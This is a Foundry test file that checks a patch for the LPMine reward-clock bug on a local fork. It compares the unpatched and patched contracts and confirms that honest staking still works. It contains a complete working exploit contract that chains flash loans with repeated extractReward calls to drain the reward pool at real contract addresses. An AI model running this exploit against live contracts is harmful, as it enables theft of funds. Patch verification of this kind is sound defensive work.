// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the LPMine (Jan 2025) reward-clock desync.
//
// The fix (patch/fix.diff): getCanClaimed() adds the accrual of BOTH stake slots
// (wto and coar) to the amount it returns, so every function that pays that amount
// (extractReward() and partakeAddLp()) now resets BOTH wtoRewardTime and
// coarRewardTime, not only the clock of the slot named by _tokenId. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/LPMine.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-01-LPMine_exp --match-path test/LPMine_patch.sol -vv

interface ILPMinePatch {
    function partakeAddLp(uint256 _tokenId, uint256 _tokenAmount, uint256 _usdtAmount, address _oldUser) external;
    function extractReward(uint256 _tokenId) external;
    function getCanClaimed(address _user) external view returns (uint256 _wtoAmount, uint256 _coarAmount);
    function userPledge(address)
        external
        view
        returns (
            uint256 wtoLpAmount,
            uint256 coarLpAmount,
            uint256 depositTime,
            uint256 wtoLpBackTime,
            uint256 coarLpBackTime,
            uint256 wtoRewardTime,
            uint256 coarRewardTime
        );
}

address constant DVM1 = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
address constant V3POOL = 0x36696169C63e42cd08ce11f5deeBbCeBae652050;
address constant PARENT = 0x114FAA79157c6Ba61818CE2A383841e56B20250B;
address constant REWARD_POOL = 0x3200Be834b791D09017Bd924c71174e47959b087;
IERC20 constant T_USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
IERC20 constant T_ZF = IERC20(0x259A9FB74d6A81eE9b3a3D4EC986F08fbb42121A);
IERC20 constant T_WTO = IERC20(0x692097F0D3Bd0dFBbbbb0EE35000729F05d598f5);
Uni_Pair_V2 constant PAIR = Uni_Pair_V2(0xBE2F4D0C39416C7C4157eBFdccB65cc2FF5fb2C4);
Uni_Router_V2 constant ROUTER = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
ILPMinePatch constant LPMINE = ILPMinePatch(0x6BBeF6DF8db12667aE88519090984e4F871e5feb);

function swapExact(address a, address b, uint256 amount, address to) {
    IERC20(a).approve(address(ROUTER), amount);
    address[] memory path = new address[](2);
    path[0] = a;
    path[1] = b;
    ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, to, block.timestamp);
}

/// The DeFiHackLabs attack from test/LPMine_exp.sol (ContractTest.testExploit /
/// dodoCall / pancakeV3FlashCallback), moved into its own contract so it can run
/// against both versions. Logic and constants are unchanged.
contract LPMineAttacker {
    CheatCodes constant cheats = CheatCodes(0x7109709ECfa91a80626fF3989D68f67F5b1DD12D);
    uint256 constant borrow_1 = 1000 ether;
    uint256 constant borrow_2 = 500_0000 ether;
    uint256 public successfulClaims;

    function run() external {
        (bool success,) = DVM1.call(
            abi.encodeWithSignature("flashLoan(uint256,uint256,address,bytes)", 0, borrow_1, address(this), "1")
        );
        require(success, "flashloan failed");
    }

    function dodoCall(address, uint256, uint256, bytes memory) public {
        swapExact(address(T_USDT), address(T_ZF), 1000 ether / 2, address(this));
        T_ZF.approve(address(LPMINE), T_ZF.balanceOf(address(this)));
        T_USDT.approve(address(LPMINE), T_USDT.balanceOf(address(this)));
        LPMINE.partakeAddLp(2, T_ZF.balanceOf(address(this)), 500 ether, PARENT);
        cheats.warp(block.timestamp + 2 hours);
        (bool success,) =
            V3POOL.call(abi.encodeWithSignature("flash(address,uint256,uint256,bytes)", address(this), borrow_2, 0, ""));
        require(success, "flash failed");
        T_USDT.transfer(DVM1, borrow_1);
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        T_USDT.transfer(address(PAIR), T_USDT.balanceOf(address(this)));
        for (uint256 i = 0; i < 2000; i++) {
            try LPMINE.extractReward(1) {
                successfulClaims++;
            } catch {
                continue;
            }
        }
        T_ZF.transfer(address(PAIR), 1); // ZF does not allow zero transfers
        PAIR.skim(address(this));
        swapExact(address(T_ZF), address(T_USDT), T_ZF.balanceOf(address(this)), address(this));
        swapExact(address(T_WTO), address(T_USDT), T_WTO.balanceOf(address(this)), address(this));
        T_USDT.transfer(V3POOL, borrow_2 + fee0);
    }

    function DVMFlashLoanCall(address sender, uint256 baseAmount, uint256 quoteAmount, bytes calldata data) external {
        dodoCall(sender, baseAmount, quoteAmount, data);
    }

    function DPPFlashLoanCall(address sender, uint256 baseAmount, uint256 quoteAmount, bytes calldata data) external {
        dodoCall(sender, baseAmount, quoteAmount, data);
    }
}

contract LPMinePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6bbef6df8db12667ae88519090984e4f871e5feb.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 45583892);
        vm.label(address(LPMINE), "LPMine");
        vm.label(REWARD_POOL, "RewardPool");
    }

    function _applyPatch() internal {
        vm.etch(address(LPMINE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// An honest user buys ZF with `usdtIn` USDT and stakes it with the same amount of
    /// USDT into the coar slot (the same deposit path the attacker uses).
    function _stakeCoar(address user, uint256 usdtIn) internal {
        deal(address(T_USDT), user, 2 * usdtIn);
        vm.startPrank(user);
        swapExact(address(T_USDT), address(T_ZF), usdtIn, user);
        T_ZF.approve(address(LPMINE), type(uint256).max);
        T_USDT.approve(address(LPMINE), type(uint256).max);
        LPMINE.partakeAddLp(2, T_ZF.balanceOf(user), usdtIn, PARENT);
        vm.stopPrank();
    }

    /// Control: the unpatched LPMine pays the same coar-slot reward over and over.
    function test_vulnerable_exploitDrainsRewardPool() public {
        uint256 poolBefore = T_WTO.balanceOf(REWARD_POOL);
        LPMineAttacker attacker = new LPMineAttacker();
        attacker.run();
        uint256 drained = poolBefore - T_WTO.balanceOf(REWARD_POOL);
        emit log_named_uint("vulnerable: successful extractReward(1) calls", attacker.successfulClaims());
        emit log_named_decimal_uint("vulnerable: reward pool WTO drained", drained, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", T_USDT.balanceOf(address(attacker)), 18);
        assertGt(attacker.successfulClaims(), 800, "the same reward is claimed hundreds of times");
        assertGt(drained, 400_000_000 ether, "reward pool drained");
        assertGt(T_USDT.balanceOf(address(attacker)), 23_000 ether, "attacker profits");
    }

    /// The patched LPMine: the same attack gets one claim, cannot repay the flash
    /// loan, and the whole transaction reverts. The reward pool keeps its WTO.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolBefore = T_WTO.balanceOf(REWARD_POOL);
        LPMineAttacker attacker = new LPMineAttacker();
        vm.expectRevert(bytes("flashloan failed"));
        attacker.run();
        emit log_named_decimal_uint("patched: reward pool WTO before", poolBefore, 18);
        emit log_named_decimal_uint("patched: reward pool WTO after", T_WTO.balanceOf(REWARD_POOL), 18);
        assertEq(T_WTO.balanceOf(REWARD_POOL), poolBefore, "reward pool untouched");
        assertEq(T_USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(T_WTO.balanceOf(address(attacker)), 0, "attacker keeps no WTO");
    }

    /// Inside the attack, before the flash loan unwinds: with the patch the coar
    /// slot's window is paid once and the next claim is worth nothing.
    function test_patched_rewardWindowPaidOnce() public {
        _applyPatch();
        address user = makeAddr("staker");
        _stakeCoar(user, 500 ether);
        vm.warp(block.timestamp + 2 hours);
        // the same donation the attacker makes, so the numbers match the attack
        deal(address(T_USDT), address(this), 5_000_000 ether);
        T_USDT.transfer(address(PAIR), 5_000_000 ether);

        uint256 poolBefore = T_WTO.balanceOf(REWARD_POOL);
        (uint256 preview,) = LPMINE.getCanClaimed(user);
        vm.prank(user);
        LPMINE.extractReward(1);
        uint256 paid = T_WTO.balanceOf(user);
        emit log_named_decimal_uint("patched: first extractReward(1) pays WTO", paid, 18);
        assertEq(paid, preview, "first claim pays the accrued reward");

        (,,,,, uint256 wtoT, uint256 coarT) = LPMINE.userPledge(user);
        assertEq(wtoT, block.timestamp, "wto clock reset");
        assertEq(coarT, block.timestamp, "coar clock reset too");
        (uint256 again,) = LPMINE.getCanClaimed(user);
        assertEq(again, 0, "nothing left to claim");

        vm.prank(user);
        vm.expectRevert(bytes("not transfer zero amount"));
        LPMINE.extractReward(1); // WTO refuses the 0-amount payout
        emit log_named_decimal_uint(
            "patched: reward pool WTO spent (claim + 6% referral)", poolBefore - T_WTO.balanceOf(REWARD_POOL), 18
        );
        assertEq(poolBefore - T_WTO.balanceOf(REWARD_POOL), paid + paid * 6 / 100, "one claim plus the referral cut");
    }

    /// Honest staking keeps working: rewards accrue with time and can be claimed
    /// again after more time passes; a re-stake settles the accrual and closes both
    /// windows, so it cannot be claimed a second time through extractReward().
    function test_patched_stakeAndClaimStillWork() public {
        _applyPatch();
        address user = makeAddr("staker");
        _stakeCoar(user, 500 ether);
        (,uint256 coarLp,,,,,) = LPMINE.userPledge(user);
        assertGt(coarLp, 0, "LP recorded");

        vm.warp(block.timestamp + 1 days);
        (uint256 day1,) = LPMINE.getCanClaimed(user);
        assertGt(day1, 0, "reward accrues");
        vm.prank(user);
        LPMINE.extractReward(1);
        assertEq(T_WTO.balanceOf(user), day1, "claim pays the accrued WTO");

        vm.warp(block.timestamp + 1 days);
        (uint256 day2,) = LPMINE.getCanClaimed(user);
        assertApproxEqRel(day2, day1, 0.01e18, "a second day accrues about the same");
        vm.prank(user);
        LPMINE.extractReward(1);
        assertEq(T_WTO.balanceOf(user), day1 + day2, "second claim pays the new day only");
        emit log_named_decimal_uint("patched: honest claim after 1 day (WTO)", day1, 18);

        // re-stake after another day: partakeAddLp pays the accrual (WTO and ZF; the
        // dumped fork state holds no ZF in the reward pool, so fund it for this test)
        deal(address(T_ZF), REWARD_POOL, 1_000_000_000 ether);
        vm.warp(block.timestamp + 1 days);
        (uint256 day3,) = LPMINE.getCanClaimed(user);
        assertGt(day3, 0, "a third day accrues");
        uint256 wtoBefore = T_WTO.balanceOf(user);
        _stakeCoar(user, 100 ether);
        // the re-stake's own ZF buy adds USDT to the pair first, so it pays a little more than the preview
        assertGe(T_WTO.balanceOf(user) - wtoBefore, day3, "re-stake settles the accrual");
        (,,,,, uint256 wtoT, uint256 coarT) = LPMINE.userPledge(user);
        assertEq(wtoT, block.timestamp, "re-stake closes the wto window");
        assertEq(coarT, block.timestamp, "re-stake closes the coar window");
        (uint256 left,) = LPMINE.getCanClaimed(user);
        assertEq(left, 0, "the settled accrual cannot be claimed again");
    }
}
